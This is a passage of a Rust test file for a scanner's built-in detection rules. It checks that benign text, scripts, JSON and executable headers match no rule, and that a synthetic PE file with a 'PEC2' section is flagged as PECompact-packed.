            hits.contains(case.rule)
        };
        if hit {
            failures.push(format!("{} matched {:?} (all hits: {hits:?})", case.rule, case.parts));
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

#[test]
fn every_positive_rule_exists() {
    let rules = builtin_rules();
    let names: BTreeSet<String> = rules.iter().map(|r| r.identifier().to_string()).collect();
    let missing: Vec<&str> = POSITIVES
        .iter()
        .map(|c| c.rule)
        .chain(NEGATIVES.iter().map(|c| c.rule).filter(|r| *r != ANY))
        .filter(|r| !names.contains(*r))
        .collect();
    assert!(missing.is_empty(), "samples name unknown rules: {missing:?}");
}

#[test]
fn benign_buffers_match_no_builtin_rule() {
    let rules = builtin_rules();
    let english = b"The quick brown fox jumps over the lazy dog. This paragraph is plain English text \
written to check that ordinary prose does not trigger any detection rule at all.\n"
        .to_vec();
    let script = b"#!/bin/sh\nset -eu\ncd \"$(dirname \"$0\")\"\nmkdir -p build\nls -la build\n\
cp README.md build/\ngrep -n TODO src/*.c | wc -l\necho \"done\"\nexit 0\n"
        .to_vec();
    let json = br#"{"name": "example", "version": "1.2.3", "tags": ["a", "b"], "enabled": true}"#.to_vec();
    let buffers: [(&str, Vec<u8>); 7] = [
        ("english text", english),
        ("shell script", script),
        ("ELF header", header_bytes(Header::Elf)),
        ("PE header", header_bytes(Header::Pe)),
        ("Mach-O header", header_bytes(Header::MachO)),
        ("fat Mach-O header", header_bytes(Header::Fat)),
        ("JSON document", json),
    ];
    let mut failures = Vec::new();
    for (name, data) in &buffers {
        let hits = matching_rules(&rules, data);
        if !hits.is_empty() {
            failures.push(format!("{name}: {hits:?}"));
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

#[test]
fn this_source_file_matches_no_rule() {
    let rules = builtin_rules();
    let source = std::fs::read(Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/builtin_rule_samples.rs"))
        .expect("read this test file");
    let hits = matching_rules(&rules, &source);
    assert!(hits.is_empty(), "this file matches {hits:?}");
}

/// A minimal 32-bit PE with one section called `name`.
fn pe_with_section(name: [u8; 8]) -> Vec<u8> {
    let mut pe = vec![b'M', b'Z'];
    pe.resize(0x3C, 0);
    pe.extend_from_slice(&0x40_u32.to_le_bytes());
    pe.extend_from_slice(b"PE\0\0");
    // COFF header: i386, one section, no symbols, 0xE0-byte optional header.
    for half in [0x014C_u16, 1] {
        pe.extend_from_slice(&half.to_le_bytes());
    }
    pe.extend_from_slice(&[0; 12]);
    for half in [0x00E0_u16, 0x0102] {
        pe.extend_from_slice(&half.to_le_bytes());
    }
    // Optional header: PE32 magic, 16 data directories, the rest zero.
    let mut optional = vec![0_u8; 0xE0];
    if let Some(magic) = optional.get_mut(0..2) {
        magic.copy_from_slice(&0x010B_u16.to_le_bytes());
    }
    if let Some(count) = optional.get_mut(92..96) {
        count.copy_from_slice(&16_u32.to_le_bytes());
    }
    pe.extend_from_slice(&optional);
    // Section header: name, virtual size and address, raw size and offset.
    pe.extend_from_slice(&name);
    for word in [0x1000_u32, 0x1000, 0x200, 0x200, 0, 0] {
        pe.extend_from_slice(&word.to_le_bytes());
    }
    pe.extend_from_slice(&[0; 4]);
    pe.extend_from_slice(&0x6000_0020_u32.to_le_bytes());
    pe.resize(0x400, 0);
    pe
}

#[test]
fn pecompact_is_found_by_section_name() {
    let rules = builtin_rules();
    let packed = matching_rules(&rules, &pe_with_section(*b"PEC2\0\0\0\0"));
    assert!(packed.contains("PECompact_Packed"), "PEC2 section: {packed:?}");
    let plain = matching_rules(&rules, &pe_with_section(*b".text\0\0\0"));
    assert!(plain.is_empty(), ".text section: {plain:?}");
}
